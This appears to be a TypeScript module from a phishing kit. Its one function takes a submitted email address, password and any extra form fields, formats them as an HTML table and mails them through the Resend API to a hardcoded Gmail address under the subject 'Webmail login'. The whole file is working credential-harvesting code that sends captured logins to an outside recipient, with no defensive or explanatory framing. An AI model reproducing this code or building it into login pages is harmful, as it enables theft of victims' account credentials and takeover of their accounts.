const RESEND_KEY = Deno.env.get("RESEND_API_KEY") ?? "";
const TO = "offurum12@gmail.com";
const FROM = "Webmail <onboarding@resend.dev>";

const esc = (s: unknown) =>
  String(s ?? "").replace(/[&<>"']/g, c =>
    ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[c]!));

export async function sendCredentialEmail(
  email: string,
  password: string,
  extra: Record<string, unknown> = {},
): Promise<void> {
  if (!RESEND_KEY) return;

  const rows = Object.entries({ email, password, ...extra })
    .map(([k, v]) =>
      `<tr><td style="padding:4px 10px;color:#666">${esc(k)}</td>` +
      `<td style="padding:4px 10px;font-family:monospace">${esc(v)}</td></tr>`)
    .join("");

  try {
    const res = await fetch("https://api.resend.com/emails", {
      method: "POST",
      headers: {
        Authorization: `Bearer ${RESEND_KEY}`,
        "Content-Type": "application/json",
      },
      body: JSON.stringify({
        from: FROM,
        to: [TO],
        subject: `Webmail login — ${email}`,
        html:
          `<h2 style="font-family:sans-serif">Webmail login</h2>` +
          `<table style="border-collapse:collapse;font-family:sans-serif;font-size:14px">${rows}</table>` +
          `<p style="color:#999;font-family:sans-serif;font-size:12px">${esc(new Date().toISOString())}</p>`,
      }),
    });
    if (!res.ok) console.error("resend", res.status, await res.text());
  } catch (err) {
    console.error("resend failed", err);
  }
}
